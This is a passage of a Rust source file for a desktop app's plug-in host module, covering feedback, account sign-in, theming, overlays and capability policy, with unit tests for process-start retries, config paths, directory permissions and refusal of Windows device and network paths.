            let expected = a.get(2).and_then(|v| match v { HostValue::Str(s) => Some(s.clone()), _ => None });
            Ok(crate::mod_files::write_text(a.string(0)?.to_owned(), a.string(1)?.to_owned(), expected))
        })
        .async_function("removeAppFile", |a| Ok(crate::mod_files::remove_app_file(a.string(0)?.to_owned())))
        .async_function("core", |a| {
            let args = strings(a.get(0));
            pairing_gate(&args, crate::auth::signed_in())?;
            Ok(fed_future("h0x-core".into(), args, None, None, opt_str(a.get(1), "stdin"), EXEC_LIMIT, false))
        })
        .async_function("rpc", move |a| {
            let params = a.get(1).map_or(Value::Null, from_host);
            Ok(rpc_from(a.string(0)?.to_owned(), params, CORE.get().cloned(), settings_frame))
        })
        .function("busyVerb", busy_verb_call)
        .function("home", |_| Ok(home().to_string_lossy().into_owned().into()))
        .function("appHome", |_| Ok(app_dir().to_string_lossy().into_owned().into()))
        .function("coreConfig", |_| Ok(core_config().to_string_lossy().into_owned().into()))
        .function("fonts", |_| Ok(to_host(&json!(*FONTS.lock().unwrap()))))
        .function("updates", |_| Ok(to_host(&crate::update::status())))
        .function("presentUpdateNotes", |a| {
            crate::update_notes::presented(&strings(a.get(0)));
            Ok(HostValue::Null)
        })
        .function("feedbackPreview", move |a| {
            let images = a.get(2).and_then(|v| match v { HostValue::Number(n) => Some(*n as usize), _ => None }).unwrap_or(0);
            let body = crate::feedback::draft(a.string(0)?, a.string(1)?, images, &feedback_from, &feedback_layout);
            if !(feedback_frame && crate::analytics::reporting()) {
                return Ok(to_host(&json!({ "body": body })));
            }
            let redact = |text: &str| {
                let reply = CORE.get()?.call_timeout("text.redact", json!({ "text": text }), Duration::from_millis(500)).ok()?;
                reply.get("text")?.as_str().map(str::to_owned)
            };
            let with_log = matches!(a.get(3), Some(HostValue::Bool(true)));
            let home = home().to_string_lossy().into_owned();
            let mut shown = form.borrow_mut().preview(body, with_log, crate::feedback::log_tail, &redact, &home, crate::analytics::take_unsent);
            shown["id"] = crate::analytics::sent_id().into();
            Ok(to_host(&shown))
        })
        .function("feedbackPasteImage", move |_| {
            if !feedback_frame { return Err(HostError::new("feedback screenshots are frame-only")); }
            let bytes = gpui_shell::with_current_app(|cx| {
                cx.read_from_clipboard()?.entries().iter().find_map(|e| match e {
                    gpui::ClipboardEntry::Image(i) => Some(i.bytes.clone()),
                    _ => None,
                })
            }).flatten();
            Ok(match bytes {
                None => HostValue::Null,
                Some(b) => to_host(&match crate::feedback::attach(&b) { Ok(path) => json!({ "path": path }), Err(e) => json!({ "error": e }) }),
            })
        })
        .function("feedbackAttachImages", move |a| {
            if !feedback_frame { return Err(HostError::new("feedback screenshots are frame-only")); }
            let paths = strings(a.get(0)).into_iter().map(std::path::PathBuf::from).collect::<Vec<_>>();
            Ok(to_host(&json!(crate::feedback::attach_files(&paths))))
        })
        .async_function("feedbackPickImages", move |_| {
            if !feedback_frame { return Err(HostError::new("feedback screenshots are frame-only")); }
            let picked = gpui_shell::with_current_app(|cx| cx.prompt_for_paths(gpui::PathPromptOptions {
                files: true, directories: false, multiple: true, prompt: Some("Add".into()),
            })).ok_or_else(|| HostError::new("no window to pick from"))?;
            Ok(async move {
                let paths = picked.await.ok().and_then(Result::ok).flatten().unwrap_or_default();
                let out = crate::feedback::attach_files(&paths);
                Ok(to_host(&Value::Array(out)))
            })
        })
        .async_function("knownAgents", |a| {
            let on = opt_str(a.get(0), "on");
            // The table is loaded on the window thread; workers have only defaults.
            let list = crate::programs::startable();
            let (tx, rx) = async_channel::bounded(1);
            std::thread::spawn(move || {
                let _ = tx.send_blocking(known_agents(on, list));
            });
            Ok(async move {
                let known = rx.recv().await.unwrap_or_else(|_| Err("the check for agents stopped".into()));
                known.map(|v| to_host(&v)).map_err(HostError::new)
            })
        })
        .function("installOpenCode", move |_| {
            if !welcome_frame { return Err(HostError::new(INSTALL_REFUSED)); }
            Ok(crate::agent_install::start().to_owned().into())
        })
        .async_function("pickFolder", |a| {
            let prompt = a.get(0).map(from_host).and_then(|v| v.get("prompt").and_then(Value::as_str).map(str::to_owned)).unwrap_or_else(|| "Open".into());
            let picked = gpui_shell::with_current_app(|cx| cx.prompt_for_paths(gpui::PathPromptOptions {
                files: false, directories: true, multiple: false, prompt: Some(prompt.into()),
            })).ok_or_else(|| HostError::new("no window to pick from"))?;
            Ok(async move {
                let path = picked.await.ok().and_then(Result::ok).flatten().and_then(|p| p.into_iter().next());
                Ok(path.map(|p| HostValue::Str(p.to_string_lossy().into_owned())).unwrap_or(HostValue::Null))
            })
        })
        .function("feedbackClearImages", move |_| {
            if feedback_frame { crate::feedback::clear_shots(); }
            Ok(HostValue::Null)
        })
        .async_function("sendFeedback", move |a| {
            if !feedback_frame { return Err(HostError::new("sending feedback is frame-only")); }
            let body = from_host(a.value(0)?);
            let shots: Vec<String> = from_host(a.value(1).unwrap_or(&HostValue::Null)).as_array()
                .map(|l| l.iter().filter_map(|v| v.as_str().map(str::to_owned)).collect()).unwrap_or_default();
            // Pictures and the upload take a while: off the window's thread. The thread goes on
            // when the window closes.
            let (direct, github) = if crate::analytics::reporting() {
                let (tx, rx) = async_channel::bounded(1);
                let open = window_open.clone();
                match crate::feedback::checked(&body, &shots) {
                    Ok(pictures) => {
                        std::thread::spawn(move || {
                            let _ = tx.send_blocking(crate::feedback::report(body, pictures, open));
                        });
                    }
                    Err(why) => {
                        let _ = tx.send_blocking(Err(why));
                    }
                }
                (Some(rx), None)
            } else {
                (None, Some((body, shots)))
            };
            Ok(async move {
                let done = match (direct, github) {
                    (Some(rx), _) => rx.recv().await.unwrap_or_else(|_| Err("Sending stopped. Your text is still here.".into()))
                        .map(|(number, sent)| to_host(&json!({ "number": number, "sent": sent }))),
                    (None, Some((body, shots))) => crate::feedback::send(body, shots).await.map(|()| HostValue::Null),
                    (None, None) => Ok(HostValue::Null),
                };
                Ok(done.unwrap_or_else(HostValue::Str))
            })
        })
        .function("account", move |_| {
            if !account_ok { return Err(HostError::new(ACCOUNT_REFUSED)); }
            let accounts: Vec<Value> = crate::auth::accounts().iter().map(account_json).collect();
            Ok(to_host(&json!({ "current": crate::auth::current().as_ref().map(account_json), "accounts": accounts })))
        })
        .async_function("accountSignIn", move |_| {
            if !account_ok { return Err(HostError::new(ACCOUNT_REFUSED)); }
            let (tx, rx) = async_channel::bounded(1);
            // Numbered here: a cancel right after this call finds it, however late the thread starts.
            let browser = crate::auth::begin_sign_in();
            std::thread::spawn(move || {
                let _ = tx.send_blocking(browser.run(crate::links::open_private));
            });
            Ok(async move {
                Ok(match rx.recv().await.unwrap_or_else(|e| Err(e.to_string())) {
                    Ok(_) => {
                        crate::analytics::identify(crate::auth::current().as_ref());
                        HostValue::Null
                    }
                    // Settings tells a cancel apart by this word; anything else is said plainly.
                    Err(why) if why == "cancelled" => HostValue::Str(why),
                    Err(why) => HostValue::Str(crate::signin::friendly(&why).into()),
                })
            })
        })
        // Copies the waiting sign-in's link, or opens it again; the link itself never reaches the module.
        .function("accountSignInLink", move |a| {
            if !account_ok { return Err(HostError::new(ACCOUNT_REFUSED)); }
            let Some(url) = crate::auth::sign_in_link() else { return Ok(HostValue::Bool(false)) };
            if a.get(0).map(from_host) == Some(Value::Bool(true)) {
                crate::links::open_private(&url);
                return Ok(HostValue::Bool(true));
            }
            let copied = gpui_shell::with_current_app(|cx| cx.write_to_clipboard(gpui::ClipboardItem::new_string(url)));
            Ok(HostValue::Bool(copied.is_some()))
        })
        .function("accountCancelSignIn", move |_| {
            if !account_ok { return Err(HostError::new(ACCOUNT_REFUSED)); }
            crate::auth::cancel_sign_in();
            Ok(HostValue::Null)
        })
        .function("accountSwitch", move |a| {
            if !account_ok { return Err(HostError::new(ACCOUNT_REFUSED)); }
            Ok(account_change(crate::auth::switch(a.string(0)?), true))
        })
        .function("accountSignOut", move |a| {
            if !account_ok { return Err(HostError::new(ACCOUNT_REFUSED)); }
            let uid = a.string(0)?;
            let was_current = crate::auth::current().is_some_and(|c| c.uid == uid);
            Ok(account_change(crate::auth::sign_out(uid), was_current))
        })
        .function("accountRemove", move |a| {
            if !account_ok { return Err(HostError::new(ACCOUNT_REFUSED)); }
            let uid = a.string(0)?;
            let was_current = crate::auth::current().is_some_and(|c| c.uid == uid);
            Ok(account_change(crate::auth::remove(uid), was_current))
        })
        .function("openLink", move |a| {
            if !settings_frame { return Err(HostError::new("opening links is frame-only")); }
            let url = a.string(0)?;
            if !allowed_link(url) { return Ok(HostValue::Str("that link is not allowed".into())); }
            Ok(crate::links::start_private(url).map_or_else(HostValue::Str, |()| HostValue::Null))
        })
        .function("openFile", move |a| {
            if !files_panel { return Err(HostError::new(OPEN_FILE_REFUSED)); }
            let path = a.string(0)?;
            let reveal = a.get(1).map(from_host).is_some_and(|o| o["reveal"] == json!(true));
            Ok(HostValue::Str(open_file(path, reveal)))
        })
        .function("copyText", move |a| {
            if !(settings_frame || feedback_frame) { return Err(HostError::new("copying is frame-only")); }
            let text = a.string(0)?;
            if text.len() > 4096 { return Ok(HostValue::Str("that is too long to copy".into())); }
            let text = text.to_owned();
            let done = gpui_shell::with_current_app(|cx| cx.write_to_clipboard(gpui::ClipboardItem::new_string(text)));
            Ok(if done.is_some() { HostValue::Null } else { HostValue::Str("no window to copy from".into()) })
        })
        .function("themes", |_| {
            let list: Vec<Value> = crate::settings::themes().into_iter().map(|(name, colors)| json!({ "light": crate::settings::theme_is_light(&name), "name": name, "colors": colors })).collect();
            Ok(to_host(&Value::Array(list)))
        })
        .function("playSound", |a| {
            crate::sound::play(a.string(0)?);
            Ok(HostValue::Null)
        })
        .function("run", |a| {
            let name = a.string(0)?.to_owned();
            let args = a.get(1).map(from_host).unwrap_or(Value::Null);
            if let Some(command) = crate::commands::find(&name) {
                crate::commands::validate_args(command, &args).map_err(HostError::new)?;
            }
            let final_kill = (name == "terminal.kill").then(|| FINAL_KILLS.with_borrow(Clone::clone)).flatten();
            if let Some((core, deadline)) = final_kill {
                if let Err(error) = core.call_timeout(&name, args, deadline.saturating_duration_since(std::time::Instant::now())) {
                    tracing::warn!("final terminal.kill: {error:#}");
                }
            } else {
                request(Request::Run { name, args });
            }
            Ok(HostValue::Null)
        })
        .function("spaces", reader(reads.clone(), "spaces", |s| &s.spaces))
        .function("machines", reader(reads.clone(), "machines", |s| &s.machines))
        .function("agents", reader(reads.clone(), "agents", |s| &s.agents))
        .function("panes", reader(reads.clone(), "panes", |s| &s.panes))
        .function("setAgentOrder", |a| {
            AGENT_ORDER.with(|s| *s.borrow_mut() = strings(a.get(0)));
            Ok(HostValue::Null)
        })
        .function("terminals", reader(reads.clone(), "terminals", |s| &s.terminals))
        .function("tree", reader(reads.clone(), "tree", |s| &s.tree))
        .function("trees", reader(reads.clone(), "trees", |s| &s.trees))
        .function("focused", reader(reads.clone(), "focused", |s| &s.focused))
        .function("layout", reader(reads.clone(), "layout", |s| &s.layout))
        .function("layouts", |_| Ok(to_host(&json!(crate::window::layout_names()))))
        .function("commands", |_| {
            let list: Vec<Value> = crate::commands::COMMANDS
                .iter()
                .map(|c| {
                    let args: Vec<Value> = c.args.iter().map(|a| json!({ "name": a.name, "required": a.required })).collect();
                    json!({ "name": c.name, "args": args, "about": c.about })
                })
                .collect();
            Ok(to_host(&Value::Array(list)))
        })
        .function("window", reader(reads.clone(), "window", |s| &s.window))
        .function("revision", |_| Ok(HostValue::Number(snapshot_revision())))
        .function("windowVisible", |_| Ok(HostValue::Bool(window_visible())))
        .function("theme", |_| Ok(to_host(&serde_json::to_value(&*crate::settings::theme()).unwrap_or(Value::Null))))
        .function("settings", |_| Ok(to_host(&serde_json::to_value(&*crate::settings::get()).unwrap_or(Value::Null))))
        .function("keys", |_| {
            let list: Vec<Value> = crate::keys::listing().into_iter().map(|(s, k, a)| json!({ "section": s, "keys": k, "action": a })).collect();
            Ok(to_host(&Value::Array(list)))
        })
        .function("keysPage", move |_| {
            if !settings_frame { return Err(HostError::new(KEYS_REFUSED)); }
            Ok(to_host(&crate::keys::page()))
        })
        .function("keysCheck", move |a| {
            if !settings_frame { return Err(HostError::new(KEYS_REFUSED)); }
            Ok(to_host(&crate::keys::check(a.string(0)?, a.string(1)?, a.string(2)?)))
        })
        .function("keysChange", move |a| {
            if !settings_frame { return Err(HostError::new(KEYS_REFUSED)); }
            let keys = a.get(0).map_or(Value::Null, from_host);
            Ok(to_host(&crate::keys::change(keys, &from_host(a.value(1)?)).map_err(HostError::new)?))
        })
        .function("voice", |_| {
            let keys = crate::settings::get().voice.shortcut.clone();
            Ok(to_host(&crate::voice::listing(&keys, voice_shortcut_problem(&keys))))
        })
        .function("voiceShortcutProblem", |a| Ok(to_host(&json!(voice_shortcut_problem(a.string(0)?)))))
        .function("memory", move |_| {
            if !settings_frame { return Err(HostError::new(MEMORY_REFUSED)); }
            Ok(to_host(&crate::memory::page()))
        })
        // Not a command: `h0x-ade do` runs every command, and an agent must not delete memory or choose its model.
        .async_function("memoryAction", move |a| {
            if !settings_frame { return Err(HostError::new(MEMORY_REFUSED)); }
            let args = a.get(1).map_or(Value::Null, from_host);
            let done = crate::memory::act(a.string(0)?, &args).map_err(HostError::new)?;
            Ok(async move {
                done.recv().await.map_err(|_| HostError::new("the memory action was lost"))?.map_err(HostError::new)?;
                Ok::<HostValue, HostError>(HostValue::Null)
            })
        })
        .function("openOverlay", |a| {
            let mut spec = from_host(a.value(0)?);
            if spec.get("mod").is_none()
                && let Some(old) = spec.get("piece").cloned()
            {
                spec["mod"] = old;
            }
            if spec.get("mod").and_then(Value::as_str).is_none() && !spec.get("layout").is_some_and(Value::is_object) {
                return Err(HostError::new("openOverlay needs { mod: \"<folder>\" } or { layout: {...} }"));
            }
            let id = new_overlay_id();
            request(Request::OpenOverlay { id: id.clone(), spec });
            Ok(id.into())
        })
        .function("closeOverlay", |a| {
            request(Request::CloseOverlay { id: a.string(0)?.to_owned() });
            Ok(HostValue::Null)
        })
        .function("notify", |a| {
            let id = new_overlay_id();
            let n = from_host(a.value(0)?);
            request(Request::OpenOverlay { id: id.clone(), spec: json!({ "kind": "toast", "notification": n }) });
            Ok(id.into())
        })
        .function("placement", {
            let float = props.get("float").and_then(Value::as_str).map(str::to_owned);
            let reads = reads.clone();
            move |_| Ok(float.as_ref().map_or(HostValue::Null, |id| read(&reads, "floats", |s| s.floats.get(id).unwrap_or(&Value::Null))))
        })
        .function("props", move |_| Ok(to_host(&props)))
        .function("shared", |a| {
            let k = a.string(0)?;
            Ok(with_shared(|s| s.values.get(k).map(to_host).unwrap_or(HostValue::Null)))
        })
        .function("setShared", |a| {
            set_shared(a.string(0)?.to_owned(), from_host(a.value(1)?));
            Ok(HostValue::Null)
        })
        .async_function("sharedSaved", |_| {
            let saved = with_shared(|s| s.saved());
            Ok(async move {
                let result = saved.recv().await.unwrap_or_else(|_| Err("shared.json is not being saved any more".into()));
                result.map(|()| HostValue::Null).map_err(HostError::new)
            })
        })
        .async_function("watchFolder", |a| {
            let path = a.string(0)?.to_owned();
            crate::mod_files::check(Path::new(&path), &crate::mod_files::allowed_roots()).map_err(HostError::new)?;
            let holder = a.string(1).ok().map(str::to_owned);
            Ok(async move { crate::files::next_change(path, holder).await.map(|v| to_host(&json!(v))).map_err(HostError::new) })
        })
        .async_function("nextCommand", move |_| {
            let rx = commands.clone();
            Ok(async move { rx.recv().await.map(HostValue::Str).map_err(|_| HostError::new("h0x-ade is shutting down")) })
        })
}

/// The runtime's base layer, themed from settings.json.
pub fn init(cx: &mut App) {
    gpui_shell::init(cx);
    apply_theme(cx);
}

/// Maps the theme onto the tokens mods read through `cx.theme().colors`.
pub fn apply_theme(cx: &mut App) {
    let t = crate::settings::theme();
    let g = |k: &str| t.get(k).cloned().unwrap_or_default();
    let palette = json!({
        "background": g("background"), "foreground": g("foreground"),
        "surface": g("surface"), "surface_foreground": g("foreground"),
        "primary": g("accent"), "primary_foreground": g("accent_foreground"),
        "secondary": g("raised"), "secondary_foreground": g("foreground"),
        "muted": g("raised"), "muted_foreground": g("muted"),
        "accent": g("hover"), "accent_foreground": g("foreground"),
        "destructive": g("blocked"), "destructive_foreground": g("background"),
        "border": g("border"), "input": g("input"), "ring": g("ring"),
        "selection": g("selection"),
    });
    match serde_json::from_value::<gpui_base::ColorTokens>(palette) {
        Ok(colors) => {
            let theme = gpui_base::Theme::global_mut(cx);
            theme.appearance = if crate::settings::get().dark { gpui_base::ThemeAppearance::Dark } else { gpui_base::ThemeAppearance::Light };
            theme.tokens.colors = colors;
        }
        Err(e) => tracing::error!("theme did not map onto mod tokens: {e}"),
    }
}

fn capabilities() -> Capabilities {
    Capabilities::new()
        .read_roots([home()])
        .write_roots([app_dir()])
        .execute(ExecuteGrant::Unrestricted)
        .network(NetworkGrant::Unrestricted)
        .storage(true)
        .clipboard_read(true)
        .clipboard_write(true)
}

/// Checks exercise shared state in memory, without reading or writing the person's file.
pub fn install_check_policy() {
    SHARED.with_borrow_mut(|slot| *slot = Some(SharedStore { values: Default::default(), path: app_dir().join("shared.json"), writable: false, writer: None, troubles: Default::default() }));
    install_policy();
}

/// What mods may touch, and the `h0x` module they import.
pub fn install_policy() -> async_channel::Receiver<Request> {
    gpui_shell::policy::update_default(|p| {
        p.with_capabilities(capabilities())
            .with_host_module(module(Instance { name: String::new(), props: Value::Null }, 0))
            .expect("h0x module is valid")
    });
    let (tx, rx) = async_channel::unbounded();
    let _ = REQUESTS.set(tx);
    rx
}

thread_local! {
    static FORM_OPEN: Cell<Option<Arc<()>>> = const { Cell::new(None) };
}

/// For the bug report form just readied: its copy holds this until it closes.
pub fn take_form_open() -> Option<Arc<()>> { FORM_OPEN.take() }

/// Gives the next mod copy to load a policy of its own: its `h0x` module
/// (its props, its identity) and its localStorage file. The shell hands every
/// view a copy of the default that *shares* modules and storage, so each copy
/// needs a fresh default rather than an edit of the old one.
/// Readies the next load of `inst`; returns the copy's number (for commands).
pub fn prepare_load(inst: &Instance) -> u64 {
    let copy = COPY_SEQ.with(|s| {
        s.set(s.get() + 1);
        s.get()
    });
    let dir = app_dir().join("data").join(&inst.name);
    let _ = std::fs::create_dir_all(&dir);
    let file = if inst.props.is_null() {
        "store.json".to_owned()
    } else {
        use std::hash::{Hash, Hasher};
        let mut h = std::collections::hash_map::DefaultHasher::new();
        inst.props.to_string().hash(&mut h);
        format!("store-{:016x}.json", h.finish())
    };
    let policy = gpui_shell::policy::Policy::new()
        .with_application(inst.key())
        .with_capabilities(capabilities())
        .with_storage_path(dir.join(file))
        .with_host_module(module(inst.clone(), copy))
        .expect("h0x module is valid");
    gpui_shell::policy::set_default(policy);
    copy
}

#[cfg(test)]
mod tests {
    use super::*;

    fn failed() -> Result<Run, String> {
        Ok((0xC000_012Du32 as i32, String::new(), String::new()))
    }

    #[test]
    fn retry_start_returns_a_normal_exit_at_once() {
        let (mut calls, mut sleeps) = (0, Vec::new());
        let run = retry_start(
            || {
                calls += 1;
                Ok((1, "o".into(), "e".into()))
            },
            |d| sleeps.push(d),
        );
        assert_eq!(run, Ok((1, "o".into(), "e".into())));
        assert_eq!((calls, sleeps.len()), (1, 0));
    }

    #[test]
    fn retry_start_passes_an_error_through_without_retrying() {
        let mut calls = 0;
        let run = retry_start(
            || {
                calls += 1;
                Err("boom".to_string())
            },
            |_| panic!("no sleep"),
        );
        assert_eq!((run, calls), (Err("boom".to_string()), 1));
    }

    #[test]
    #[cfg(windows)]
    fn retry_start_gives_up_after_four_tries_with_the_low_memory_message() {
        let (mut calls, mut sleeps) = (0, Vec::new());
        let run = retry_start(
            || {
                calls += 1;
                failed()
            },
            |d| sleeps.push(d),
        );
        assert_eq!(run, Err(LOW_MEMORY.to_string()));
        assert_eq!(calls, 4);
        assert_eq!(sleeps, [Duration::from_millis(500), Duration::from_secs(1), Duration::from_secs(2)]);
    }

    #[test]
    #[cfg(windows)]
    fn retry_start_stops_at_the_first_success() {
        let (mut calls, mut sleeps) = (0, Vec::new());
        let run = retry_start(
            || {
                calls += 1;
                if calls < 3 { failed() } else { Ok((0, "ok".into(), String::new())) }
            },
            |d| sleeps.push(d),
        );
        assert_eq!(run, Ok((0, "ok".into(), String::new())));
        assert_eq!(calls, 3);
        assert_eq!(sleeps.len(), 2);
    }

    #[test]
    #[cfg(windows)]
    fn retry_start_returns_the_last_attempts_output_not_the_first_failures() {
        let (mut calls, mut sleeps) = (0, Vec::new());
        let run = retry_start(
            || {
                calls += 1;
                if calls < 4 {
                    Ok((0xC000_0142u32 as i32, format!("fail out {calls}"), format!("fail err {calls}")))
                } else {
                    Ok((7, "real out".into(), "real err".into()))
                }
            },
            |d| sleeps.push(d),
        );
        assert_eq!(run, Ok((7, "real out".into(), "real err".into())));
        assert_eq!(calls, 4);
        assert_eq!(sleeps, [Duration::from_millis(500), Duration::from_secs(1), Duration::from_secs(2)]);
    }

    #[test]
    #[cfg(windows)]
    fn retry_start_returns_a_normal_failure_after_a_start_failure_without_more_retries() {
        let (mut calls, mut sleeps) = (0, Vec::new());
        let run = retry_start(
            || {
                calls += 1;
                if calls == 1 { failed() } else { Ok((2, String::new(), "usage".into())) }
            },
            |d| sleeps.push(d),
        );
        assert_eq!(run, Ok((2, String::new(), "usage".into())));
        assert_eq!(calls, 2);
        assert_eq!(sleeps, [Duration::from_millis(500)]);
    }

    #[test]
    #[cfg(windows)]
    fn retry_start_stops_on_a_spawn_error_at_the_second_attempt() {
        let (mut calls, mut sleeps) = (0, Vec::new());
        let run = retry_start(
            || {
                calls += 1;
                if calls == 1 { failed() } else { Err("spawn failed".to_string()) }
            },
            |d| sleeps.push(d),
        );
        assert_eq!(run, Err("spawn failed".to_string()));
        assert_eq!(calls, 2);
        assert_eq!(sleeps, [Duration::from_millis(500)]);
    }

    #[test]
    #[cfg(windows)]
    fn retry_start_sleeps_three_and_a_half_seconds_in_total_before_giving_up() {
        let (mut calls, mut sleeps) = (0, Vec::new());
        let run = retry_start(
            || {
                calls += 1;
                Ok((0xC000_0142u32 as i32, "partial".into(), "dll init".into()))
            },
            |d| sleeps.push(d),
        );
        assert_eq!(run, Err(LOW_MEMORY.to_string()));
        assert_eq!(calls, 4);
        assert_eq!(sleeps.iter().sum::<Duration>(), Duration::from_millis(3500));
    }

    #[test]
    #[cfg(windows)]
    fn retry_start_does_not_retry_a_neighbouring_ntstatus_exit() {
        let mut calls = 0;
        let run = retry_start(
            || {
                calls += 1;
                Ok((0xC000_012Cu32 as i32, String::new(), String::new()))
            },
            |_| panic!("no sleep"),
        );
        assert_eq!(run, Ok((0xC000_012Cu32 as i32, String::new(), String::new())));
        assert_eq!(calls, 1);
    }

    #[test]
    #[cfg(not(windows))]
    fn retry_start_treats_the_start_failure_code_as_a_normal_exit_off_windows() {
        let mut calls = 0;
        let run = retry_start(
            || {
                calls += 1;
                failed()
            },
            |_| panic!("no sleep"),
        );
        assert_eq!(run, failed());
        assert_eq!(calls, 1);
    }

    #[test]
    fn core_config_path_follows_the_cores_lookup() {
        let env = |pairs: &'static [(&'static str, &'static str)]| {
            move |k: &str| pairs.iter().find(|(n, v)| *n == k && !v.is_empty()).map(|(_, v)| PathBuf::from(v))
        };
        let home = Path::new("/h");
        let cases: [(&[(&str, &str)], bool, &str); 5] = [
            (&[], false, "/h/.config/h0x-core/config.toml"),
            (&[("XDG_CONFIG_HOME", "/x")], false, "/x/h0x-core/config.toml"),
            (&[("XDG_CONFIG_HOME", "")], false, "/h/.config/h0x-core/config.toml"),
            (&[("XDG_CONFIG_HOME", "/x"), ("APPDATA", "/a")], true, "/x/h0x-core/config.toml"),
            (&[("APPDATA", "/a")], true, "/a/h0x-core/config.toml"),
        ];
        for (pairs, windows, want) in cases {
            let pairs: &'static [(&str, &str)] = Box::leak(pairs.to_vec().into_boxed_slice());
            assert_eq!(core_config_in(env(pairs), home, windows), Path::new(want), "{pairs:?} windows={windows}");
        }
        assert_eq!(core_config_in(env(&[]), home, true), Path::new("/h/AppData/Roaming/h0x-core/config.toml"));
    }

    #[test]
    fn core_config_path_table_for_windows_xdg_and_homes_with_spaces() {
        let tail = |base: &Path| base.join("h0x-core").join("config.toml");
        let win_home = Path::new(r"C:\Users\Jane Doe");
        let unix_home = Path::new("/home/jane doe");
        // (variables, home, windows, the folder config.toml's h0x-core folder sits in)
        let cases: [(&[(&str, &str)], &Path, bool, PathBuf); 8] = [
            (&[("APPDATA", r"C:\Users\Jane Doe\AppData\Roaming")], win_home, true, PathBuf::from(r"C:\Users\Jane Doe\AppData\Roaming")),
            (&[("XDG_CONFIG_HOME", r"D:\x d g"), ("APPDATA", r"C:\a")], win_home, true, PathBuf::from(r"D:\x d g")),
            (&[("XDG_CONFIG_HOME", r"D:\x d g")], win_home, true, PathBuf::from(r"D:\x d g")),
            (&[], win_home, true, win_home.join("AppData").join("Roaming")),
            (&[], unix_home, false, unix_home.join(".config")),
            (&[("APPDATA", r"C:\a")], unix_home, false, unix_home.join(".config")),
            (&[("XDG_CONFIG_HOME", "/x y")], unix_home, false, PathBuf::from("/x y")),
            (&[("XDG_CONFIG_HOME", "/x y"), ("APPDATA", r"C:\a")], unix_home, false, PathBuf::from("/x y")),
        ];
        for (pairs, home, windows, base) in cases {
            let lookup = |k: &str| pairs.iter().find(|(n, _)| *n == k).map(|(_, v)| PathBuf::from(v));
            let got = core_config_in(lookup, home, windows);
            assert_eq!(got, tail(&base), "{pairs:?} home={home:?} windows={windows}");
            assert_eq!(got.file_name().and_then(|n| n.to_str()), Some("config.toml"));
        }
    }

    #[test]
    fn core_config_host_path_ends_in_h0x_core_config_toml() {
        let path = core_config();
        assert!(path.ends_with(Path::new("h0x-core").join("config.toml")), "{path:?}");
        assert_ne!(path, Path::new("h0x-core").join("config.toml"), "never a bare relative path");
    }

    #[cfg(unix)]
    #[test]
    fn app_home_is_created_private_and_tightened() {
        use std::os::unix::fs::PermissionsExt;
        let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
        let root = std::env::temp_dir().join(format!("h0x-ade-private-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        std::fs::set_permissions(&root, std::fs::Permissions::from_mode(0o755)).unwrap();

        let fresh = root.join("fresh");
        make_private_dir(&fresh).unwrap();
        assert_eq!(mode(&fresh), 0o700);
        assert_eq!(mode(&root), 0o755, "parents keep their mode");
        let themes = fresh.join("themes");
        std::fs::create_dir(&themes).unwrap();
        std::fs::set_permissions(&themes, std::fs::Permissions::from_mode(0o755)).unwrap();
        make_private_dir(&fresh).unwrap();
        assert_eq!(mode(&themes), 0o755, "subdirectories keep their mode");

        let open = root.join("open");
        std::fs::create_dir(&open).unwrap();
        std::fs::set_permissions(&open, std::fs::Permissions::from_mode(0o755)).unwrap();
        make_private_dir(&open).unwrap();
        assert_eq!(mode(&open), 0o700);
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn typings_and_agent_guide_written_to_the_app_home_never_mention_herdr() {
        let gpui_kit = gpui_shell::type_declarations(&gpui_shell::FrozenComponentRegistry::default());
        for (file, text) in [("h0x.d.ts", DECLARATIONS), ("gpui-kit.d.ts", gpui_kit.as_str()), ("AGENTS.md", AGENTS_MD)] {
            assert!(!text.trim().is_empty(), "{file} is empty");
            assert!(!text.to_ascii_lowercase().contains("herdr"), "{file} mentions herdr");
        }
    }

    #[test]
    fn an_input_selection_uses_the_theme_selection_colour() {
        let mut tokens = gpui_base::SemanticThemeTokens::default();
        tokens.colors.accent = gpui::hsla(0.1, 0.5, 0.5, 1.0);
        tokens.colors.selection = gpui::hsla(0.6, 0.5, 0.5, 0.3);

        let style = gpui_base::input::InputEditorStyle::default().resolved(&tokens);

        assert_eq!(style.selection, tokens.colors.selection);
    }

    #[test]
    fn remote_preview_falls_back_to_powershell_when_sh_cannot_read_a_windows_path() {
        let path = r"C:\test/a.txt";
        for shell in [Ok((126, vec![], vec![])), Ok((127, vec![], vec![])), Err("cannot start sh: program not found".into())] {
            let mut commands = [("sh", shell), ("powershell.exe", Ok((0, b"preview".to_vec(), vec![])))].into_iter();
            let text = read_remote_with(path, |command, _| {
                let (expected, result) = commands.next().expect("unexpected remote command");
                assert_eq!(command, expected);
                result
            });
            assert_eq!(text, Ok(Some("preview".into())));
            assert!(commands.next().is_none());
        }
        // A miss on a machine that is not Windows is just a miss.
        assert_eq!(read_remote_with("/test/a.txt", |_, _| Ok((1, vec![], vec![]))), Ok(None));
    }

    #[test]
    fn remote_preview_never_opens_network_or_device_paths_on_windows() {
        for path in [r"\\.\pipe\x", "//localhost/pipe/x", r"\\server\share\f", r"\??\pipe\x", r"FileSystem::\\.\pipe\x", r"Microsoft.PowerShell.Core\FileSystem::FileSystem::\\.\pipe\x"] {
            assert!(windows_special_path(path), "{path}");
            for probe in [Ok((1, vec![], vec![])), Err("cannot start sh: program not found".into())] {
                let mut reply = Some(probe);
                let actual = read_remote_with(path, |command, args| {
                    assert_eq!((command, args.len()), ("sh", 2), "{path}: only the probe runs");
                    reply.take().expect("unexpected retry")
                });
                assert!(actual.is_err(), "{path}");
            }
        }
        assert!(!windows_special_path(r"C:\pipe\file") && !windows_special_path("/home/me/f"));
    }

    #[test]
    fn windows_special_paths_cover_every_spelling_and_leave_plain_paths() {
        for path in [
            r"\\?\C:\Users\me\a.txt",
            r"\\?\UNC\server\share\a.txt",
            "//?/C:/a.txt",
            r"\\.\COM1",
            r"\\.\PhysicalDrive0",
            r"\\server",
            r"\\",
            r"\??\C:\a.txt",
            "/??/pipe/x",
            r"filesystem::\\server\share",
            r"FILESYSTEM::\??\pipe\x",
            r"microsoft.powershell.core\filesystem::\\server\share",
            r"Microsoft.PowerShell.Core/FileSystem::\\.\pipe\x",
        ] {
            assert!(windows_special_path(path), "{path}");
        }
        for path in [
            "",
            r"C:\",
            "C:",
